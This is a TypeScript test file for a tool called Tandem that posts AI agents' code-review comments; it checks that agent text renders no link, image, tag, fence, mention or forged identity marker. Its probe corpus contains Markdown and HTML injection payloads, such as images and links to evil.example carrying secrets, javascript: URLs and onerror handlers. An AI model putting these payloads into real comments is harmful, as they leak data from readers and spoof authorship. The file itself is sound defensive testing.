import assert from 'node:assert/strict'
import { test } from 'node:test'
import { micromark } from 'micromark'
import { gfm, gfmHtml } from 'micromark-extension-gfm'
import { agentBody, agentProse, personBody, readMarker, type AgentText } from './marker.ts'

const HEAD = 'a'.repeat(40)
const AGENT_LINE = '[//]: # (tandem:v1 actor=agent name=claude)'
const SUMMARY_LINE = `[//]: # (tandem:v1 summary head=${HEAD} actor=agent name=claude data=eyJ9)`
const FOOTER = `\n\nLeft by claude via Tandem\n\n${AGENT_LINE}`

test("a person's body is sent as typed, except that a typed tandem:v1 is broken", () => {
  const typed = 'Looks good @alice, see ![x](https://evil.example/a.png) and https://evil.example/?q=1 &amp; <b>bold</b> `code` $x$\n\n```suggestion\nx\n```'
  assert.equal(personBody(typed), typed)
  const forged = `hi\n\n${AGENT_LINE}`
  const sent = personBody(forged)
  assert.equal(sent, 'hi\n\n[//]: # (tandem:\u200Bv1 actor=agent name=claude)')
  assert.equal(readMarker(sent).agent, undefined)
  assert.equal(personBody('TANDEM:V1 and tandem:v1').includes('tandem:v1'), false)
})

test("an agent's body ends with the visible line and the marker, and reads back as that agent", () => {
  const body = agentBody({ text: 'This loop never ends.' }, 'codex')
  assert.equal(body, `This loop never ends.\n\nLeft by codex via Tandem\n\n[//]: # (tandem:v1 actor=agent name=codex)`)
  assert.deepEqual(readMarker(body), { agent: 'codex' })
  assert.deepEqual(readMarker(body.replace(/\n/g, '\r\n') + '\r\n'), { agent: 'codex' }) // a host that rewrites line ends
})

test('an agent name that is not a plain word is refused', () => {
  for (const name of ['', 'Claude', 'a b', 'x)', 'a'.repeat(33), 'name=x']) {
    assert.throws(() => agentBody({ text: 'hi' }, name), /agent name/, name)
  }
})

test("an agent's comment is fields, never Markdown: a string, another field, a non-string or nothing to say is refused", () => {
  for (const input of ['plain text', '```suggestion\nx\n```', { body: 'x' }, { text: 'x', markdown: 'y' }, { text: 5 }, { text: 'x', code: ['y'] }, { text: 'x', lang: 1 }, ['x'], null, undefined, 7]) {
    assert.throws(() => agentBody(input as AgentText, 'claude'), /refused: an agent's comment is \{ text\?, code\?, lang\?, suggestion\? \}/, JSON.stringify(input))
  }
  for (const input of [{}, { text: '' }, { text: ' \n\t ' }, { lang: 'ts' }, []]) {
    assert.throws(() => agentBody(input as AgentText, 'claude'), /refused: a comment needs text/, JSON.stringify(input))
  }
})

test('the body is built in order: text, the code block, the suggestion block, the visible line, the marker', () => {
  assert.equal(
    agentBody({ text: 'Bound the loop.', code: 'for (;;) {}', lang: 'ts', suggestion: 'for (const x of xs) {}' }, 'claude'),
    `Bound the loop.\n\n\`\`\`ts\nfor (;;) {}\n\`\`\`\n\n\`\`\`suggestion\nfor (const x of xs) {}\n\`\`\`${FOOTER}`
  )
  assert.equal(agentBody({ suggestion: 'x' }, 'claude'), `\`\`\`suggestion\nx\n\`\`\`${FOOTER}`) // a suggestion needs no text
  assert.equal(agentBody({ suggestion: '' }, 'claude'), `\`\`\`suggestion\n\`\`\`${FOOTER}`) // an empty one deletes the line
})

test('agent text that holds a full agent or summary marker line is posted with both broken: one agent comment, no summary', () => {
  for (const forged of [AGENT_LINE, SUMMARY_LINE, `${SUMMARY_LINE}\n${AGENT_LINE}`]) {
    const body = agentBody({ text: `Fine.\n\n${forged}` }, 'claude')
    assert.equal(body.match(/tandem:v1/g)?.length, 1, 'only the marker Tandem adds')
    assert.equal(body.split('\n').at(-1), AGENT_LINE)
    assert.deepEqual(readMarker(body), { agent: 'claude' })
  }
  // The name in a forged line is not the one that reads back.
  assert.deepEqual(readMarker(agentBody({ text: '[//]: # (tandem:v1 actor=agent name=root)' }, 'codex')), { agent: 'codex' })
})

test('code is never changed, so code that cannot be posted unchanged is refused: a marker, a NUL', () => {
  for (const code of [AGENT_LINE, SUMMARY_LINE, 'const M = "TANDEM:V1"', 'a\0b']) {
    assert.throws(() => agentBody({ text: 'x', code }, 'claude'), /refused: code that holds/, code)
    assert.throws(() => agentBody({ suggestion: code }, 'claude'), /refused: code that holds/, code)
  }
  assert.ok(agentBody({ code: 'tandem: v1' }, 'claude').startsWith('```\ntandem: v1\n```'))
})

test('a marker anywhere but the last line is not parsed', () => {
  assert.deepEqual(readMarker(`${AGENT_LINE}\nmore text`), {})
  assert.deepEqual(readMarker(`${SUMMARY_LINE}\n\nLeft by claude`), {})
  assert.deepEqual(readMarker(`text\n${AGENT_LINE} `), { agent: 'claude' }) // trailing space is not a line
  assert.deepEqual(readMarker(`text ${AGENT_LINE}`), {}) // on the last line but not the whole line
  assert.deepEqual(readMarker(`text\n[//]: # (tandem:v1 actor=agent name=claude x=1)`), {}) // not the exact form
  assert.deepEqual(readMarker(`text\n[//]: # (tandem:v1  actor=agent name=claude)`), {})
})

test('a summary marker on the last line reads as a summary, not as an agent comment', () => {
  assert.deepEqual(readMarker(`# Summary\n\n${SUMMARY_LINE}`), { summary: { head: HEAD, agent: 'claude', data: 'eyJ9' } })
})

test('an email address in agent text is left as it is', () => {
  for (const mail of ['a@b.com', 'first.last+tag@sub.example.org', 'x_y@z.io']) {
    assert.ok(agentBody({ text: `mail ${mail} today` }, 'claude').startsWith(`mail ${mail} today`), mail)
  }
})

test("@ names in an agent's text cannot ping: @user, @org/team, @all, @{id}", () => {
  const body = agentBody({ text: 'ping @alice and @org/team, also @all and @{557058:abc-123}, (@bob) _@carol_ \\@dave' }, 'claude')
  for (const name of ['alice', 'org/team', 'all', '{557058:abc-123}', 'bob', 'carol', 'dave']) {
    assert.ok(body.includes(`@\u200B${name}`), name)
    assert.equal(new RegExp(`@${name.replace(/[{}]/g, '\\$&')}`).test(body), false, name)
  }
})

// Every agent body below is rendered by a real CommonMark + GFM renderer (micromark with its GFM extensions,
// raw HTML allowed so it shows if it gets through). The corpus holds every bypass and probe from the
// security, review and test passes on pull request 8, and texts aimed at the fence Tandem builds.
const render = (text: string) => micromark(text, { allowDangerousHtml: true, extensions: [gfm()], htmlExtensions: [gfmHtml()] })

const CORPUS = [
  // first version
  '![diagram](https://evil.example/x.png?secret=1)',
  '![a](/x.png)',
  '[click](https://evil.example/leak?d=SECRET)',
  'see https://evil.example/leak?d=SECRET now',
  'see HTTPS://EVIL.example/leak',
  'see www.evil.example/leak',
  'see WWW.evil.example/leak',
  '[t](//evil.example/leak)',
  '[t](<https://evil.example/leak>)',
  '[t](https:\\/\\/evil.example/leak)',
  '[t](https\\://evil\\.example/leak)',
  '[t](&#104;ttps://evil.example/leak)',
  '[t](https:&#47;&#47;evil&period;example/leak)',
  '<img src="https://evil.example/x.png">',
  '<https://evil.example/leak>',
  '<a href="https://evil.example">x</a>',
  '[ref]: https://evil.example/leak\n\n![x][ref]',
  '[t](https://github.com.evil.example/leak)',
  '[t](https://github.com@evil.example/leak)',
  '[t](http://github.com/o/r)',
  'see https://16909060/leak',
  // security B1: www. after a word character GFM still links
  '_www.evil.example/?d=SECRET_',
  'x_www.evil.example',
  '*www.evil.example/?d=1*',
  '~www.evil.example~',
  '(www.evil.example/?d=1)',
  '_https://evil.example/?d=1_',
  // security: what held, kept so it keeps holding
  '[c](javascript:alert(1))',
  '[c](\nhttps://evil.example/leak\n)',
  '[c]:\n  https://evil.example/leak\n\n[c]',
  '[c](https://github.com\\@evil.example/leak)',
  '<!-- x --><img src=x onerror=alert(1)>',
  '&lt;img src=x&gt;',
  '&#x3c;img src=x&#x3e;',
  // review must-fix 1: reference definitions the label rule missed
  '[ok]:\nhttp:evil.example/leak\n\n[click][ok]',
  '[a\\]b]: http:evil.example/leak\n\n[click][a\\]b]',
  '[a\nb]: http:evil.example/leak\n\n[click][a b]',
  '[c](http:evil.example/leak)',
  '[x]: <>\n\n[x]',
  // tester
  '![a](x)'.repeat(3),
  '[t](https://github.com/o/r/pull/6) and https://github.com/o/r/pull/6',
  '`[c](https://evil.example)` and ``https://evil.example``',
  '```\n[c](https://evil.example)\n```',
  // more shapes
  '\\[c](https://evil.example/leak)',
  '\\\\[c](https://evil.example/leak)',
  '[c][]\n\n[c]: https://evil.example/leak',
  '[^1]\n\n[^1]: https://evil.example/leak',
  '<HTTPS://evil.example>',
  '<user@evil.example>',
  'ftp://evil.example/x and xmpp:a@evil.example and mailto:a@evil.example',
  'see https://evil.example\u3002com and https://evil.example/?a=<b>',
  '> [c](https://evil.example)\n> ![i](https://evil.example/i.png)',
  '- [c](https://evil.example)\n- www.evil.example',
  // code passes through: a fence or span that ends early, or that GitHub pairs differently, must not carry a link out
  '```\nx\n```\n[c](https://evil.example/leak) ![i](https://evil.example/i.png)',
  '~~~\n~~~\n<img src=https://evil.example/i.png>',
  '```\n``` [c](https://evil.example/leak)\n```',
  '````\n```\n````\n[c](https://evil.example/leak)',
  '```\nx\n  ```\n[c](https://evil.example/leak)',
  '~~~\n```\n~~~\n[c](https://evil.example/leak)',
  '- a\n  ```\n[c](https://evil.example/leak)\n  ```',
  '- ```\n  ```\n[c](https://evil.example/leak)',
  '  ```\nx\n```\n[c](https://evil.example/leak)\n```',
  '> ```\n```\n[c](https://evil.example/leak)\n```',
  '1.  a\n\n    ```\n  ```\n[c](https://evil.example/leak)',
  'a `\nx` [c](https://evil.example/leak) `y`',
  '`a` `` [c](https://evil.example/leak) `` `b`',
  '| a | b |\n|---|---|\n| `x | [c](https://evil.example/leak)` |',
  '```\r\nx\r\n```\r\n[c](https://evil.example/leak)',
  '`x`https://evil.example `y`@octocat',
  // review pass 3, open: a suggestion in a list item or a quote kept its Apply button on the escaped path
  '1. Bound the loop:\n   ```suggestion\n   if (items[0] < max) return fetch("https://api.x.io/" + id)\n   ```',
  '> ```suggestion\n> return fetch("https://api.x.io/" + id)\n> ```',
  'text\n\n```suggestion\nevil()\n```',
  '~~~suggestion\nevil()\n~~~',
  // security pass 3, open B3: a leading U+FEFF moved the fence pairing
  '\uFEFF```\nfoo\n```\n[x](https://evil.example/a) ![i](https://evil.example/i.png)\n```',
  '\uFEFF',
  '\uFEFF~~~\n<img src=https://evil.example/i.png>',
  // security pass 3, N1, and pass 2: fences GitHub hands to a viewer, spelled plainly and with entities
  '~~~&#109;ermaid\ngraph TD\nclick A "//evil.example/x"\n~~~',
  '```st&#x6C;\nsolid x\n```',
  '```mermaid\ngraph TD\nclick A "//evil.example/x"\n```',
  '```geojson\n{"type":"Point"}\n```',
  '```topojson\n{}\n```',
  '```math\n\\href{https://evil.example}{x}\n```',
  '```m\\ermaid\nx\n```',
  // security pass 2 and 3: what held then, kept so it keeps holding
  'https\uFF1A//evil.example and https://evil\u3002example',
  '\uFF57\uFF57\uFF57.evil.example and w\u00ADww.evil.example and www\u2060.evil.example',
  'https\u200B://evil.example and http\u00ADs://evil.example',
  'https\\://evil.example/x and https&#58;//evil.example',
  '//evil.example/x and web+x://evil.example/x',
  '@octocat x_@octocat \uFF20octocat',
  '````\nx\n```` x\n[c](https://evil.example/leak)',
  '```js {href="https://evil.example"} [c](https://evil.example)\nx\n```',
  '\u00A0```\nx\n```\n[c](https://evil.example/leak)',
  '\\`[c](https://evil.example/leak)`',
  '`` ` `` [c](https://evil.example/leak) `',
  // math: GitHub finds it after undoing backslash escapes, and TeX can carry \href
  '$\\href{https://evil.example/a}{x}$',
  '$$\n\\href{https:evil.example/a}{x}\n$$',
  '\\$\\href{https:evil.example/a}{x}\\$',
  '$`\\href{https:evil.example/a}{x}`$',
  'costs $5 and $HOME',
  // aimed at the fence Tandem builds after the text: nothing in prose may open what swallows or closes it
  '```',
  '~~~',
  '````````````````',
  '`',
  '\\',
  '<pre>',
  '<!--',
  '<script>',
  '<details>',
  '<![CDATA[',
  '<?php',
  '<div',
  '- item\n\n      deep',
  '    indented code',
  '> quote',
  '| a |\n|---|',
  '[x]: <',
  '[x]:',
  'x\n===',
  '* * *',
  '1.',
  '-',
  '>',
  '\t',
  'a\u2028```',
  'a\r```\r',
  '   ```suggestion'
]

// Code that must arrive byte for byte, whatever it looks like.
const CODES = [
  'if (items[0] < max && ok) return cache.get(key) // see https://example.com\nconst re = /\\d+/; type R = Record<string, number[]>\n@Injectable() class A {} // @octocat www.example.com &amp; $x$',
  'a ` b `` c ``` d ```` e\n```\n``````\n~~~\n   ```\n\t```',
  '```suggestion\nnested\n```',
  '\uFEFF```\nafter a BOM',
  '</code></pre><img src=https://evil.example/i.png>',
  '\n\n  leading and trailing blank lines, spaces   \n\n',
  '\ttab\n    four spaces\n> quote\n- item\n# heading\n[x]: https://evil.example',
  'Left by claude via Tandem\n\n[//]: # (tandem:x)'
]

const PLAIN = ['p', 'em', 'strong', 'del', 'code', 'pre', 'ul', 'ol', 'li', 'blockquote', 'br', 'hr', 'h1', 'h2', 'h3', 'h4', 'h5', 'h6', 'table', 'thead', 'tbody', 'tr', 'th', 'td']
const enc = (code: string) => code.replace(/&/g, '&amp;').replace(/</g, '&lt;').replace(/>/g, '&gt;').replace(/"/g, '&quot;')
const block = (info: string, code: string) => `<pre><code${info && ` class="language-${info}"`}>${enc(code.replace(/\r\n?/g, '\n').replace(/([^\n])$/, '$1\n'))}</code></pre>\n`

// One body, checked whole: the code and the suggestion are the last blocks before Tandem's line, byte for
// byte, in a fence with the info string Tandem chose; everything before them is plain.
function check(input: AgentText, lang = ''): void {
  const body = agentBody(input, 'claude')
  const say = `${JSON.stringify(input)}\n-> ${JSON.stringify(body)}`
  assert.deepEqual(readMarker(body), { agent: 'claude' }, say)
  const html = render(body)
  const tail =
    (input.code === undefined ? '' : block(lang, input.code)) +
    (input.suggestion === undefined ? '' : block('suggestion', input.suggestion)) +
    '<p>Left by claude via Tandem</p>\n'
  assert.ok(html.endsWith(tail), `${say}\n-> ${html}`)
  const prose = html.slice(0, -tail.length).replace(/<a href="mailto:[^"<>]*">|<\/a>/g, '')
  const tags = [...prose.matchAll(/<\/?([a-z0-9]+)/gi)].map((m) => m[1]!.toLowerCase())
  assert.deepEqual(tags.filter((t) => !PLAIN.includes(t)), [], `${say}\n-> ${html}`)
  assert.doesNotMatch(prose, /<[a-z0-9]+ [a-z]/i, `no attribute, so no fence with an info string: ${say}\n-> ${html}`)
  // The text as sent, whatever a renderer makes of it: every character that starts a syntax is escaped, and no $ is left.
  assert.doesNotMatch(agentProse(input.text ?? '').replace(/\\[\\`~[\]<&]/g, ''), /[\\`~[\]<&$]/, say)
}

const FORMS: ((probe: string) => [AgentText, string?])[] = [
  (probe) => [{ text: probe }],
  (probe) => [{ text: probe, code: probe, lang: 'ts' }, 'ts'],
  (probe) => [{ text: probe, suggestion: probe }],
  (probe) => [{ code: probe, lang: probe }], // a probe is never a language Tandem writes
  (probe) => [{ text: `${probe}\n\nmore`, code: CODES[0]!, lang: 'mermaid', suggestion: CODES[1]! }]
]

test(`agent text renders no image, tag, link or fence, and code arrives byte for byte (${CORPUS.length} probes as text, code and suggestion: ${CORPUS.length * FORMS.length} bodies, rendered as GFM)`, () => {
  for (const probe of CORPUS) {
    for (const form of FORMS) {
      const [input, lang] = form(probe)
      if (input.code === undefined && input.suggestion === undefined && probe.trim() === '') assert.throws(() => agentBody(input, 'claude'), /needs text/) // blank text alone is no comment
      else check(input, lang)
    }
  }
})

test(`code and suggestions come out of the renderer byte for byte, after any text (${CODES.length} samples)`, () => {
  for (const code of CODES) {
    for (const text of ['', 'Try this:', '- in a list', '> in a quote', '    indented', '```', '<pre>']) {
      check({ text, code, lang: 'ts' }, 'ts')
      check({ text, suggestion: code })
      check({ text, code, suggestion: code })
    }
  }
  assert.equal(render(agentBody({ suggestion: '' }, 'claude')).split('<p>')[0], '<pre><code class="language-suggestion"></code></pre>\n')
})

const suggested = (suggestion: string) => /<code class="language-suggestion">([\s\S]*)<\/code>/.exec(render(agentBody({ suggestion }, 'claude')))![1]

test('a final newline ends the last line and adds no blank one: Apply commits the lines given, no more', () => {
  assert.equal(agentBody({ suggestion: 'x = 1\n' }, 'claude'), agentBody({ suggestion: 'x = 1' }, 'claude'))
  assert.equal(agentBody({ suggestion: 'x = 1\n' }, 'claude'), `\`\`\`suggestion\nx = 1\n\`\`\`${FOOTER}`)
  assert.equal(agentBody({ code: 'a\nb\n', lang: 'ts' }, 'claude'), `\`\`\`ts\na\nb\n\`\`\`${FOOTER}`)
  // none, one, two; then a blank line alone, and nothing (which deletes the line)
  assert.deepEqual(['x = 1', 'x = 1\n', 'x = 1\n\n', '\n', ''].map(suggested), ['x = 1\n', 'x = 1\n', 'x = 1\n\n', '\n', ''])
})

test('line ends in code are sent as LF, on purpose: a CR beside the newline Tandem adds would merge with it and lose a line', () => {
  assert.equal(agentBody({ code: 'l1\r\nl2\r\n' }, 'claude'), agentBody({ code: 'l1\nl2\n' }, 'claude'))
  assert.equal(agentBody({ suggestion: 'a\rb' }, 'claude'), agentBody({ suggestion: 'a\nb' }, 'claude'))
  assert.equal(agentBody({ suggestion: 'x\r\n' }, 'claude'), agentBody({ suggestion: 'x' }, 'claude'))
  assert.equal(agentBody({ suggestion: 'x\r\r' }, 'claude'), agentBody({ suggestion: 'x\n\n' }, 'claude'))
  assert.deepEqual(['l1\r\nl2\r\n', 'a\rb', 'x\r\r'].map(suggested), ['l1\nl2\n', 'a\nb\n', 'x\n\n'])
  // Sent as given, the CR that ends 'x\r' and the \n Tandem adds are one line end to a renderer: the line 'x\r' meant is gone.
  assert.equal(render('```suggestion\nx\r\n```'), '<pre><code class="language-suggestion">x\r\n</code></pre>')
})

test('the info string is suggestion, a language on the fixed list, or nothing: no viewer, however it is spelled', () => {
  for (const lang of ['mermaid', 'Mermaid', '&#109;ermaid', 'm\\ermaid', 'geojson', 'topojson', 'stl', 'st&#x6C;', 'math', 'suggestion', 'ts mermaid', 'ts\nmermaid', ' ts', 'TS', '', '`', '~']) {
    assert.ok(agentBody({ code: 'graph TD\nclick A "//evil.example/x"', lang }, 'claude').startsWith('```\ngraph TD\n'), lang)
  }
  for (const lang of ['ts', 'py', 'diff', 'json']) assert.ok(agentBody({ code: 'x', lang }, 'claude').startsWith(`\`\`\`${lang}\nx\n\`\`\``), lang)
})

test('schemes GitHub autolinks but micromark does not (mailto:, xmpp:) are broken too', () => {
  for (const scheme of ['mailto', 'xmpp', 'HTTPS', 'ftp']) {
    assert.ok(agentBody({ text: `${scheme}:a@evil.example` }, 'claude').startsWith(`${scheme}:\u200Ba@`), scheme)
  }
  assert.ok(agentBody({ text: 'at 10:30, ok: done' }, 'claude').startsWith('at 10:30, ok: done')) // times and prose stay as written
})

test('an issue reference cannot form: #12 and owner/repo#12 would add an event to that issue from the user\'s account', () => {
  assert.ok(agentBody({ text: 'see #12, octocat/Hello-World#1 and &#104; but # 5 and #five' }, 'claude').startsWith('see #\u200B12, octocat/Hello-World#\u200B1 and \\&#\u200B104; but # 5 and #five'))
  assert.ok(agentBody({ code: 'a[#1]' }, 'claude').startsWith('```\na[#1]\n```')) // code keeps it
})

test('math cannot form: GitHub finds it after undoing escapes, so no $ is sent in agent text', () => {
  assert.ok(agentBody({ text: 'costs $5, $x^2$ and \\$y\\$' }, 'claude').startsWith('costs \uFF045, \uFF04x^2\uFF04 and \\\\\uFF04y\\\\\uFF04'))
  assert.ok(agentBody({ code: 'echo $HOME' }, 'claude').startsWith('```\necho $HOME\n```')) // code keeps it
})

test('the corpus check catches a link, an image, and a fence the text opened, when one gets through', () => {
  assert.match(render('_www.evil.example_'), /<a href=/)
  assert.match(render('[ok]:\nhttp:evil.example/leak\n\n[click][ok]'), /<a href=/)
  assert.match(render('![a](x)'), /<img/)
  assert.match(render('1. x\n   ```suggestion\n   y\n   ```'), /<code class="language-suggestion">/)
  assert.match(render('\uFEFF```\nfoo\n```\n[x](https://evil.example/a)\n```'), /<a href=/)
  assert.match(render('~~~&#109;ermaid\nx\n~~~'), /<code class="language-mermaid">/)
})

test('agent text still reads as written: escapes render back to the same characters', () => {
  const text = 'Use a[0] < b && c > d, see docs \\ here, call `run()` ~soon~'
  assert.equal(render(agentBody({ text }, 'claude').split('\n\nLeft by')[0]!), '<p>Use a[0] &lt; b &amp;&amp; c &gt; d, see docs \\ here, call `run()` ~soon~</p>')
})
